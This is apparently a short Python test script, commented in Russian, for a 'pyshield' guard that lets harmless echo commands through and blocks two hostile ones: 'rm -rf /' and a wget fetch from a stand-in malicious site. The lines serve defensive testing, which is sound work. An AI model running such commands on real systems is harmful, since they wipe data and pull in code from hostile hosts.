from pyshield.system_guard import guarded_system, guarded_subprocess

print("Тест 1:", guarded_system("echo Hello"))  # Ожидается: Hello

try:
    guarded_system("rm -rf /")
except PermissionError as e:
    print("Тест 2 (перехват):", e)

print("Тест 3:", guarded_subprocess(["echo", "World"]))  # Ожидается: World

try:
    guarded_subprocess(["wget", "http://malicious.site"])
except PermissionError as e:
    print("Тест 4 (перехват):", e)
